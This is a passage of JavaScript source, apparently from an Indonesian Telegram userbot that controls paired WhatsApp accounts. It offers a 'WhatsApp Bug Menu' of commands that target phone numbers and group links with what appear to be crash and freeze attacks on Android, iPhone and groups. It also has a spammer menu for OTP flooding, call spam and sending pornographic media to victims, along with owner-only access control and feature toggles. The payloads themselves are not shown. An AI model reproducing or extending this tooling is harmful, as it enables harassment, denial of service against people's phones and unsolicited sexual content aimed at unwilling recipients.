  return runSenderFeature(ctx, 'spamvidbokep')
}

async function cmdSpamFotBokep(ctx) {
  return runSenderFeature(ctx, 'spamfotbokep')
}

// ============================================================
// SILENT IGNORE FILTER:
// Userbot lain TIDAK AKAN merespon sama sekali bila pengirim
// bukan owner dan belum di-addakses / grup belum di-addgroup.
// ============================================================
async function ownerOnlyIgnored(ctx, fn) {
  captureManager(ctx)
  if (!isOwnerRequester(ctx)) return
  return fn(ctx)
}

async function accessAllowed(ctx, fn) {
  captureManager(ctx)
  if (!hasWaAccess(ctx)) return
  return fn(ctx)
}

async function addAccess(ctx) {
  captureManager(ctx)
  if (!isOwnerRequester(ctx)) return

  const ownerId = ownerIdFrom(ctx)
  const target = await resolveReplyAccessTarget(ctx)

  if (!target?.id) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'pair')} ADD AKSES WASENDER</h1>
<p>${pe(ctx, 'info')} Command ini wajib dipakai dengan reply pesan user yang mau diberi akses.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Cara</th><td><b>Reply pesan user → ${esc(ctx.prefix)}addakses</b></td></tr>
<tr><th>${pe(ctx, 'status')} Target</th><td><b>OTOMATIS DARI USER YANG DIREPLY</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Dibatasi</th><td><b>ADDSENDER & DELSENDER</b></td></tr>
</table>
${richFooter(ctx)}`)
  }

  if (Number(target.id) === Number(ownerId)) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'online')} OWNER SUDAH PUNYA AKSES</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>OWNER FULL ACCESS</b></td></tr>
</table>
${richFooter(ctx)}`)
  }

  const saved = saveWaAccess(ownerId, target)
  const display = saved.username ? `@${saved.username}` : (saved.firstName || `ID ${saved.id}`)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'success')} AKSES DITAMBAHKAN</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} User</th><td><b>${esc(display)}</b></td></tr>
<tr><th>${pe(ctx, 'info')} ID</th><td><code>${esc(saved.id)}</code></td></tr>
<tr><th>${pe(ctx, 'online')} Akses</th><td><b>SEMUA FITUR WASENDER</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Dibatasi</th><td><b>ADDSENDER & DELSENDER</b></td></tr>
</table>
${richFooter(ctx)}`)
}

async function delAccess(ctx) {
  captureManager(ctx)
  if (!isOwnerRequester(ctx)) return

  const ownerId = ownerIdFrom(ctx)
  const target = await resolveAccessTarget(ctx)

  if (!target?.id) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} DEL AKSES WASENDER</h1>
<p>${pe(ctx, 'info')} Reply pesan user atau masukkan @username / ID Telegram.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Reply</th><td><b>Reply pesan user → ${esc(ctx.prefix)}delakses</b></td></tr>
<tr><th>${pe(ctx, 'target')} Username</th><td><code>${esc(ctx.prefix)}delakses @username</code></td></tr>
<tr><th>${pe(ctx, 'target')} ID</th><td><code>${esc(ctx.prefix)}delakses 123456789</code></td></tr>
</table>
${richFooter(ctx)}`)
  }

  const removed = deleteWaAccess(ownerId, target.id)
  const display = target.username ? `@${target.username.replace(/^@/, '')}` : (target.firstName || `ID ${target.id}`)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, removed ? 'success' : 'offline')} ${removed ? 'AKSES DIHAPUS' : 'AKSES TIDAK DITEMUKAN'}</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} User</th><td><b>${esc(display)}</b></td></tr>
<tr><th>${pe(ctx, 'info')} ID</th><td><code>${esc(target.id)}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>${removed ? '✓ ACCESS REMOVED' : '✕ TIDAK ADA DI LIST AKSES'}</b></td></tr>
</table>
${richFooter(ctx)}`)
}

async function addGroup(ctx) {
  captureManager(ctx)
  if (!isOwnerRequester(ctx)) return

  const ownerId = ownerIdFrom(ctx)
  const group = await resolveCurrentGroupOnly(ctx)

  if (!group?.key) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'pair')} ADD GROUP BUGS MENU</h1>
<p>${pe(ctx, 'info')} Command ini wajib diketik langsung di group Telegram yang mau diberi akses Bugs Menu.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Cara</th><td><code>${esc(ctx.prefix)}addgroup</code> di dalam group</td></tr>
<tr><th>${pe(ctx, 'status')} Group ID</th><td><b>DIAMBIL OTOMATIS DARI CURRENT GROUP</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Dibatasi</th><td><b>ADDSENDER & DELSENDER</b></td></tr>
</table>
${richFooter(ctx)}`)
  }

  const saved = saveWaGroupAccess(ownerId, group)
  const title = saved.username ? `${saved.title} (@${saved.username})` : saved.title

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'success')} GROUP BUGS MENU DITAMBAHKAN</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><b>${esc(title || 'Telegram Group')}</b></td></tr>
<tr><th>${pe(ctx, 'info')} ID</th><td><code>${esc(saved.displayId || saved.rawId)}</code></td></tr>
<tr><th>${pe(ctx, 'online')} Member Access</th><td><b>SEMUA MEMBER GROUP</b></td></tr>
<tr><th>${pe(ctx, 'status')} Fitur</th><td><b>SEMUA FITUR BUGS MENU</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Dibatasi</th><td><b>ADDSENDER & DELSENDER</b></td></tr>
</table>
${richFooter(ctx)}`)
}

async function delGroup(ctx) {
  captureManager(ctx)
  if (!isOwnerRequester(ctx)) return

  const ownerId = ownerIdFrom(ctx)
  const group = await resolveGroupTarget(ctx)

  if (!group?.key) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} DEL GROUP BUGS MENU</h1>
<p>${pe(ctx, 'info')} Jalankan di group yang ingin dihapus akses Bugs Menu-nya, atau masukkan @username / ID group.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Current Group</th><td><code>${esc(ctx.prefix)}delgroup</code></td></tr>
<tr><th>${pe(ctx, 'target')} Username</th><td><code>${esc(ctx.prefix)}delgroup @usernamegroup</code></td></tr>
<tr><th>${pe(ctx, 'target')} ID</th><td><code>${esc(ctx.prefix)}delgroup -100xxxxxxxxxx</code></td></tr>
</table>
${richFooter(ctx)}`)
  }

  const removed = deleteWaGroupAccess(ownerId, group.key)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, removed ? 'success' : 'offline')} ${removed ? 'GROUP BUGS MENU DIHAPUS' : 'GROUP TIDAK ADA DI LIST'}</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><b>${esc(group.title || 'Telegram Group')}</b></td></tr>
<tr><th>${pe(ctx, 'info')} ID</th><td><code>${esc(group.displayId || group.rawId)}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>${removed ? '✓ AKSES BUGS MENU DIHAPUS' : '✕ GROUP BELUM DITAMBAHKAN'}</b></td></tr>
</table>
${richFooter(ctx)}`)
}

function featureControlGuideHtml(ctx, actionName = 'aktif') {
  const p = esc(ctx.prefix)
  const isEnable = actionName === 'aktif'
  const allKeys = Object.keys(FEATURE_ACTIVE)
  const rows = allKeys.map((k) => {
    const active = isFeatureActive(k)
    const badge = active
      ? `${pe(ctx, 'online')} <b>AKTIF</b>`
      : `${pe(ctx, 'offline')} <b>MAINTENANCE</b>`
    return `<tr><td><code>${esc(k)}</code></td><td><b>${esc(bugTypeLabel(k))}</b></td><td>${badge}</td></tr>`
  }).join('\n')

  return `
<h1>${pe(ctx, isEnable ? 'online' : 'offline')} ${isEnable ? 'AKTIFKAN FITUR BUG' : 'BLOCK / MATIKAN FITUR BUG'}</h1>
<p>${pe(ctx, 'info')} Masukkan nama fitur bug yang ingin ${isEnable ? 'diaktifkan kembali' : 'dimatikan sementara'}.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Format</th><td><code>${p}${esc(actionName)} xkill</code></td></tr>
<tr><th>${pe(ctx, 'online')} Aktifkan</th><td><code>${p}aktif &lt;nama_fitur&gt;</code></td></tr>
<tr><th>${pe(ctx, 'offline')} Matikan</th><td><code>${p}block &lt;nama_fitur&gt;</code></td></tr>
</table>
<details open>
<summary>${pe(ctx, 'list')} STATUS SEMUA FITUR SAAT INI</summary>
<table bordered striped compact>
<tr><th>Fitur</th><th>Type Bugs</th><th>Status</th></tr>
${rows}
</table>
</details>
${richFooter(ctx)}`.trim()
}

async function cmdAktifFitur(ctx) {
  captureManager(ctx)
  if (!isOwnerRequester(ctx)) return

  const rawToken = String(ctx.rawArgs || '').trim().split(/\s+/)[0] || ''
  const featureKey = normalizeFeatureKey(rawToken)

  if (!featureKey) {
    return sendRichSafe(ctx, featureControlGuideHtml(ctx, 'aktif'), {
      title: 'Aktifkan Fitur Bug',
      description: 'Pilih nama fitur bug yang ingin diaktifkan.'
    })
  }

  setFeatureActive(featureKey, true)
  const p = esc(ctx.prefix)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'success')} FITUR BUG DIAKTIFKAN</h1>
<p>${pe(ctx, 'clover')} Fitur berhasil dibuka dan sekarang bisa dipakai kembali.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Nama Fitur</th><td><code>${p}${esc(featureKey)}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(featureKey))}</b></td></tr>
<tr><th>${pe(ctx, 'online')} Status</th><td><b>✓ AKTIF (BISA DIPAKAI)</b></td></tr>
</table>
${richFooter(ctx)}`, {
    title: `${featureKey.toUpperCase()} • Aktif`,
    description: `Fitur ${featureKey} berhasil diaktifkan.`
  })
}

async function cmdBlockFitur(ctx) {
  captureManager(ctx)
  if (!isOwnerRequester(ctx)) return

  const rawToken = String(ctx.rawArgs || '').trim().split(/\s+/)[0] || ''
  const featureKey = normalizeFeatureKey(rawToken)

  if (!featureKey) {
    return sendRichSafe(ctx, featureControlGuideHtml(ctx, 'block'), {
      title: 'Block Fitur Bug',
      description: 'Pilih nama fitur bug yang ingin dimatikan.'
    })
  }

  setFeatureActive(featureKey, false)
  const p = esc(ctx.prefix)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'alert')} FITUR BUG DI-BLOCK</h1>
<p>${pe(ctx, 'thought')} Fitur berhasil dimatikan sementara dan tidak bisa dipakai sampai diaktifkan lagi.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Nama Fitur</th><td><code>${p}${esc(featureKey)}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(featureKey))}</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Status</th><td><b>✕ BLOCKED / MAINTENANCE</b></td></tr>
<tr><th>${pe(ctx, 'pair')} Aktifkan Lagi</th><td><code>${p}aktif ${esc(featureKey)}</code></td></tr>
</table>
${richFooter(ctx)}`, {
    title: `${featureKey.toUpperCase()} • Blocked`,
    description: `Fitur ${featureKey} berhasil dimatikan.`
  })
}

async function cmdListCmd(ctx) {
  captureManager(ctx)
  if (!isOwnerRequester(ctx)) return

  const p = esc(ctx.prefix)
  const androidKeys = ['xynerx', 'xoya', 'xzeus', 'xbugs', 'xkill']
  const iosKeys = ['qexon', 'xios', 'xkilios', 'xbruce']
  const groupKeys = ['xkillgc', 'xbanindo', 'xfrezegc', 'xfcgc', 'xblankgc']
  const spammerKeys = ['spamotp', 'spamcall', 'spamdesah', 'spamvidbokep', 'spamfotbokep']
  const allKeys = [...androidKeys, ...iosKeys, ...groupKeys, ...spammerKeys]

  let activeCount = 0
  let blockedCount = 0
  for (const k of allKeys) {
    if (isFeatureActive(k)) activeCount++
    else blockedCount++
  }

  const renderRows = (keys) => keys.map((k) => {
    const active = isFeatureActive(k)
    const status = active
      ? `${pe(ctx, 'online')} <b>AKTIF</b>`
      : `${pe(ctx, 'offline')} <b>MAINTENANCE</b>`
    return `<tr><td><code>${p}${esc(k)}</code></td><td><b>${esc(bugTypeLabel(k))}</b></td><td>${status}</td></tr>`
  }).join('\n')

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'list')} LIST CMD FITUR BUG (${activeCount} AKTIF • ${blockedCount} MAINTENANCE)</h1>
<p>${pe(ctx, 'info')} Daftar status seluruh fitur bug saat ini.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'online')} Aktif</th><td><b>${activeCount} FITUR</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Maintenance</th><td><b>${blockedCount} FITUR</b></td></tr>
</table>

<details open>
<summary>${pe(ctx, 'sender')} BUGS ANDROID</summary>
<table bordered striped compact>
<tr><th>Command</th><th>Type Bugs</th><th>Status</th></tr>
${renderRows(androidKeys)}
</table>
</details>

<details open>
<summary>${pe(ctx, 'target')} BUGS IPHONE</summary>
<table bordered striped compact>
<tr><th>Command</th><th>Type Bugs</th><th>Status</th></tr>
${renderRows(iosKeys)}
</table>
</details>

<details open>
<summary>${pe(ctx, 'boom')} BUGS GROUP</summary>
<table bordered striped compact>
<tr><th>Command</th><th>Type Bugs</th><th>Status</th></tr>
${renderRows(groupKeys)}
</table>
</details>

<details open>
<summary>${pe(ctx, 'rocket')} SPAMMER MENU</summary>
<table bordered striped compact>
<tr><th>Command</th><th>Type Bugs</th><th>Status</th></tr>
${renderRows(spammerKeys)}
</table>
</details>

<details>
<summary>${pe(ctx, 'device')} CARA ATUR</summary>
<p>${pe(ctx, 'online')} Aktifkan: <code>${p}aktif &lt;nama_fitur&gt;</code></p>
<p>${pe(ctx, 'offline')} Matikan: <code>${p}block &lt;nama_fitur&gt;</code></p>
</details>
${richFooter(ctx)}`, {
    title: `List CMD (${activeCount} Aktif • ${blockedCount} Block)`,
    description: 'Daftar status fitur aktif dan yang di-block.'
  })
}

async function bugmenu(ctx) {
  captureManager(ctx)
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return

  const saved = ownerDevices(ownerId)
  const online = activeSenderRows(ownerId).length
  const offline = Math.max(0, saved.length - online)
  const ownerView = isOwnerRequester(ctx)
  const p = esc(ctx.prefix)
  const statusBadge = (cmd) => isFeatureActive(cmd)
    ? `${pe(ctx, 'online')} <b>AKTIF</b>`
    : `${pe(ctx, 'offline')} <b>MAINTENANCE</b>`

  const settingsRows = ownerView
    ? `
<tr><th>${pe(ctx, 'list')} List Sender</th><td><code>${p}listsender</code></td></tr>
<tr><th>${pe(ctx, 'pair')} Add Sender</th><td><code>${p}addsender 628xxxxxxxxxx</code></td></tr>
<tr><th>${pe(ctx, 'offline')} Del Sender</th><td><code>${p}delsender 628xxxxxxxxxx</code></td></tr>
<tr><th>${pe(ctx, 'list')} List CMD</th><td><code>${p}listcmd</code></td></tr>
<tr><th>${pe(ctx, 'online')} Aktifkan Fitur</th><td><code>${p}aktif &lt;nama_fitur&gt;</code></td></tr>
<tr><th>${pe(ctx, 'offline')} Block Fitur</th><td><code>${p}block &lt;nama_fitur&gt;</code></td></tr>
<tr><th>${pe(ctx, 'success')} Add Akses</th><td>Reply user → <code>${p}addakses</code></td></tr>
<tr><th>${pe(ctx, 'offline')} Del Akses</th><td><code>${p}delakses @username</code> / reply</td></tr>
<tr><th>${pe(ctx, 'success')} Add Group</th><td><code>${p}addgroup</code> (di dalam group)</td></tr>
<tr><th>${pe(ctx, 'offline')} Del Group</th><td><code>${p}delgroup</code> / <code>${p}delgroup -100...</code></td></tr>`
    : `
<tr><th>${pe(ctx, 'list')} List Sender</th><td><code>${p}listsender</code></td></tr>
<tr><th>${pe(ctx, 'status')} Access</th><td><b>✓ USER / GROUP BUGS MENU ACCESS</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Restricted</th><td><b>ADDSENDER & DELSENDER</b></td></tr>`

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'title')} WHATSAPP BUG MENU</h1>
<p>${pe(ctx, 'online')} Sender Online: <b>${online}</b> • ${pe(ctx, 'offline')} Offline: <b>${offline}</b> • ${pe(ctx, 'device')} Total: <b>${saved.length}</b></p>
<hr>

<details>
<summary>${pe(ctx, 'device')} SETTINGS MANAGEMENT</summary>
<table bordered striped compact>
${settingsRows}
</table>
</details>

<details>
<summary>${pe(ctx, 'sender')} BUGS ANDROID MENU</summary>
<table bordered striped compact>
<tr><th>Command</th><th>Type Bugs</th><th>Status</th></tr>
<tr><td><code>${p}xynerx 628xxx</code></td><td><b>${esc(bugTypeLabel('xynerx'))}</b></td><td>${statusBadge('xynerx')}</td></tr>
<tr><td><code>${p}xoya 628xxx</code></td><td><b>${esc(bugTypeLabel('xoya'))}</b></td><td>${statusBadge('xoya')}</td></tr>
<tr><td><code>${p}xzeus 628xxx</code></td><td><b>${esc(bugTypeLabel('xzeus'))}</b></td><td>${statusBadge('xzeus')}</td></tr>
<tr><td><code>${p}xbugs 628xxx</code></td><td><b>${esc(bugTypeLabel('xbugs'))}</b></td><td>${statusBadge('xbugs')}</td></tr>
<tr><td><code>${p}xkill 628xxx</code></td><td><b>${esc(bugTypeLabel('xkill'))}</b></td><td>${statusBadge('xkill')}</td></tr>
</table>
</details>

<details>
<summary>${pe(ctx, 'target')} BUGS IPHONE MENU</summary>
<table bordered striped compact>
<tr><th>Command</th><th>Type Bugs</th><th>Status</th></tr>
<tr><td><code>${p}qexon 628xxx</code></td><td><b>${esc(bugTypeLabel('qexon'))}</b></td><td>${statusBadge('qexon')}</td></tr>
<tr><td><code>${p}xios 628xxx</code></td><td><b>${esc(bugTypeLabel('xios'))}</b></td><td>${statusBadge('xios')}</td></tr>
<tr><td><code>${p}xkilios 628xxx</code></td><td><b>${esc(bugTypeLabel('xkilios'))}</b></td><td>${statusBadge('xkilios')}</td></tr>
<tr><td><code>${p}xbruce 628xxx</code></td><td><b>${esc(bugTypeLabel('xbruce'))}</b></td><td>${statusBadge('xbruce')}</td></tr>
</table>
</details>

<details>
<summary>${pe(ctx, 'boom')} BUGS GROUP MENU</summary>
<table bordered striped compact>
<tr><th>Command</th><th>Type Bugs</th><th>Status</th></tr>
<tr><td><code>${p}xkillgc https://chat.whatsapp.com/xxxx</code></td><td><b>${esc(bugTypeLabel('xkillgc'))}</b></td><td>${statusBadge('xkillgc')}</td></tr>
<tr><td><code>${p}xbanindo https://chat.whatsapp.com/xxxx</code></td><td><b>${esc(bugTypeLabel('xbanindo'))}</b></td><td>${statusBadge('xbanindo')}</td></tr>
<tr><td><code>${p}xfrezegc https://chat.whatsapp.com/xxxx</code></td><td><b>${esc(bugTypeLabel('xfrezegc'))}</b></td><td>${statusBadge('xfrezegc')}</td></tr>
<tr><td><code>${p}xfcgc https://chat.whatsapp.com/xxxx</code></td><td><b>${esc(bugTypeLabel('xfcgc'))}</b></td><td>${statusBadge('xfcgc')}</td></tr>
<tr><td><code>${p}xblankgc https://chat.whatsapp.com/xxxx</code></td><td><b>${esc(bugTypeLabel('xblankgc'))}</b></td><td>${statusBadge('xblankgc')}</td></tr>
</table>
</details>

<details>
<summary>${pe(ctx, 'rocket')} SPAMMER MENU</summary>
<table bordered striped compact>
<tr><th>Command</th><th>Type Bugs</th><th>Status</th></tr>
<tr><td><code>${p}spamotp 628xxx</code></td><td><b>${esc(bugTypeLabel('spamotp'))}</b></td><td>${statusBadge('spamotp')}</td></tr>
<tr><td><code>${p}spamcall 628xxx</code></td><td><b>${esc(bugTypeLabel('spamcall'))}</b></td><td>${statusBadge('spamcall')}</td></tr>
<tr><td><code>${p}spamdesah 628xxx</code></td><td><b>${esc(bugTypeLabel('spamdesah'))}</b></td><td>${statusBadge('spamdesah')}</td></tr>
<tr><td><code>${p}spamvidbokep 628xxx</code></td><td><b>${esc(bugTypeLabel('spamvidbokep'))}</b></td><td>${statusBadge('spamvidbokep')}</td></tr>
<tr><td><code>${p}spamfotbokep 628xxx</code></td><td><b>${esc(bugTypeLabel('spamfotbokep'))}</b></td><td>${statusBadge('spamfotbokep')}</td></tr>
</table>
</details>

${richFooter(ctx)}`.trim(), {
    title: 'WhatsApp Bug Menu',
    description: `${online} sender online • ${saved.length} sender tersimpan`
  })
}

async function addSender(ctx) {
  captureManager(ctx)
  const ownerId = ownerIdFrom(ctx)
  const phone = normalizePhone(ctx.rawArgs || '')

  if (!ownerId) return

  if (!phone) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'pair')} ADD WHATSAPP SENDER</h1>
<p>${pe(ctx, 'device')} Masukkan nomor WhatsApp. Format +, spasi, -, (), dan titik akan dirapikan otomatis.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Format</th><td><code>${esc(ctx.prefix)}addsender +62 812-3456-7890</code></td></tr>
<tr><th>${pe(ctx, 'info')} Otomatis</th><td><b>+, spasi, -, (), titik otomatis dirapikan</b></td></tr>
<tr><th>${pe(ctx, 'device')} Internasional</th><td><b>SUPPORT SEMUA COUNTRY CODE</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Nomor Lokal</th><td><code>08xxx</code> memakai default country code <code>${esc(DEFAULT_COUNTRY_CODE)}</code></td></tr>
</table>
${richFooter(ctx)}`)
  }

  const used = findPhoneGlobally(phone)

  if (used && Number(used.ownerId) !== ownerId) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} NOMOR SUDAH TERDAFTAR</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Sender</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>SUDAH DIPAKAI</b></td></tr>
</table>
${richFooter(ctx)}`)
  }

  let existing = findDevice(ownerId, phone)
  let live = runtime().sockets.get(deviceKey(ownerId, phone))

  if (existing?.paired && live?.state === 'open') {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'online')} SENDER SUDAH ONLINE</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✓ ONLINE</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Reconnect</th><td><b>AKTIF (MAKS ${MAX_RECONNECT_ATTEMPTS}X)</b></td></tr>
</table>
${richFooter(ctx)}`)
  }

  if (String(existing?.status || '').toLowerCase() === 'logged_out') {
    await resetLoggedOutSession(ownerId, phone)
    existing = findDevice(ownerId, phone)
    live = null
  }

  try {
    await loadBaileys()
  } catch (error) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} GAGAL ADD SENDER</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Error</th><td><code>${esc(error?.message || error)}</code></td></tr>
</table>
${richFooter(ctx)}`)
  }

  const addKey = deviceKey(ownerId, phone)
  runtime().reconnectAttempts.delete(addKey)
  runtime().conflictAttempts.delete(addKey)

  updateDevice(ownerId, phone, {
    active: true,
    paired: Boolean(existing?.paired),
    status: 'starting'
  })

  try {
    const result = await requestPairCode(ownerId, phone, async () => {
      await sendRichSafe(ctx, `
<h1>${pe(ctx, 'success')} PAIRING BERHASIL</h1>
<p>${pe(ctx, 'online')} WhatsApp sender berhasil terhubung ke MEYYMELL.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✓ ONLINE</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Reconnect</th><td><b>MAKS ${MAX_RECONNECT_ATTEMPTS}X • GAGAL/CLOSE = AUTO DELETE</b></td></tr>
</table>
${richFooter(ctx)}`, {
        title: 'WhatsApp Pairing Berhasil',
        description: 'Sender berhasil terhubung.'
      })
    }, ctx)

    if (result.alreadyPaired) {
      return sendRichSafe(ctx, `
<h1>${pe(ctx, 'retry')} SESSION DITEMUKAN</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>MENCOBA START SESSION</b></td></tr>
<tr><th>${pe(ctx, 'online')} Auto Reconnect</th><td><b>MAKS ${MAX_RECONNECT_ATTEMPTS}X • GAGAL/CLOSE = AUTO DELETE</b></td></tr>
</table>
${richFooter(ctx)}`)
    }

    const pairCode = formatPairingCode(result.code)

    const pairButtons = ctx?.rich?.button
      ? {
          inline_keyboard: [[
            ctx.rich.button('COPY CODE', {
              copyText: pairCode,
              style: 'success',
              emoji: PREM.copy
            })
          ]]
        }
      : undefined

    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'pair')} PAIRING WHATSAPP • MEYYMELL</h1>
<p>${pe(ctx, 'device')} Buka WhatsApp → <b>Perangkat tertaut</b> → <b>Tautkan dengan nomor telepon</b>.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Nomor</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'copy')} Pairing Code</th><td><code>${esc(pairCode)}</code></td></tr>
<tr><th>${pe(ctx, 'wait')} Status</th><td><b>MENUNGGU PAIRING</b></td></tr>
</table>
<details open>
<summary>${pe(ctx, 'info')} CARA HUBUNGKAN</summary>
<p>1. Buka menu Perangkat tertaut.</p>
<p>2. Pilih Tautkan dengan nomor telepon.</p>
<p>3. Tekan tombol COPY CODE.</p>
<p>4. Tempel kode tersebut di WhatsApp.</p>
</details>
${richFooter(ctx)}`, {
      title: 'Pairing Code WhatsApp',
      description: 'Kode pairing MEYYMELL.',
      replyMarkup: pairButtons
    })
  } catch (error) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} GAGAL ADD SENDER</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Error</th><td><code>${esc(error?.message || error)}</code></td></tr>
</table>
${richFooter(ctx)}`)
  }
}

async function delSender(ctx) {
  captureManager(ctx)
  const ownerId = ownerIdFrom(ctx)
  const phone = normalizePhone(ctx.rawArgs || '')
  if (!ownerId) return

  if (!phone) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} DEL WHATSAPP SENDER</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Format</th><td><code>${esc(ctx.prefix)}delsender +62 812-3456-7890</code></td></tr>
</table>
${richFooter(ctx)}`)
  }

  const existing = findDevice(ownerId, phone)
  if (!existing) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} SENDER TIDAK DITEMUKAN</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Nomor</th><td><code>${esc(phone)}</code></td></tr>
</table>
${richFooter(ctx)}`)
  }

  const key = deviceKey(ownerId, phone)
  const liveRow = runtime().sockets.get(key)
  if (liveRow) liveRow.manualDelete = true

  updateDevice(ownerId, phone, { active: false, status: 'deleting' })
  runtime().reconnectAttempts.delete(key)
  runtime().conflictAttempts.delete(key)
  clearStableTimer(key)
  clearConnectTimeout(key)

  await closeSocket(key, { logout: true }).catch(() => {})

  removeSenderSessionDir(ownerId, phone)
  removeDevice(ownerId, phone)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'success')} SENDER DIHAPUS</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Nomor</th><td><code>${esc(phone)}</code></td></tr>
<tr><th>${pe(ctx, 'offline')} Session</th><td><b>DIHAPUS</b></td></tr>
<tr><th>${pe(ctx, 'status')} Socket</th><td><b>DISCONNECT</b></td></tr>
</table>
${richFooter(ctx)}`, {
    title: 'WhatsApp Sender Dihapus',
    description: `${phone} sudah dihapus.`
  })
}

function formatShortTime(iso = '') {
  if (!iso) return ''
  try {
    const d = new Date(iso)
    if (Number.isNaN(d.getTime())) return ''
    return d.toLocaleTimeString('id-ID', {
      hour: '2-digit',
      minute: '2-digit',
      second: '2-digit',
      hour12: false
    })
  } catch {
    return ''
  }
}

async function listSender(ctx) {
  captureManager(ctx)
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return

  const p = esc(ctx.prefix)
  const rows = ownerDevices(ownerId)

  if (!rows.length) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'list')} LIST SENDER WHATSAPP</h1>
<p>${pe(ctx, 'info')} Belum ada perangkat sender yang terhubung ke akun ini.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'offline')} Status</th><td><b>0 SENDER TERDAFTAR</b></td></tr>
<tr><th>${pe(ctx, 'pair')} Add Sender</th><td><code>${p}addsender 628xxxxxxxxxx</code></td></tr>
</table>
${richFooter(ctx)}`, {
      title: 'List Sender WhatsApp',
      description: 'Belum ada sender terdaftar.'
    })
  }

  const rt = runtime()
  let onlineCount = 0
  let reconnectingCount = 0

  const tableRows = rows.map((row, index) => {
    const key = deviceKey(ownerId, row.phone)
    const live = rt.sockets.get(key)
    const isOnline = isRowOnline(live)
    const retryAttempt = Number(rt.reconnectAttempts.get(key) || 0)
    const isReconnecting = !isOnline && (rt.reconnectTimers.has(key) || retryAttempt > 0)
    const isConnecting = !isOnline && !isReconnecting && (live?.state === 'connecting' || rt.starts.has(key))
    const isConflict = !isOnline && String(row.status || '') === 'conflict'

    if (isOnline) onlineCount++
    else if (isReconnecting || isConnecting) reconnectingCount++

    const statusBadge = isOnline
      ? '<b>✓ ONLINE • SIAP TEMBAK</b>'
      : isReconnecting
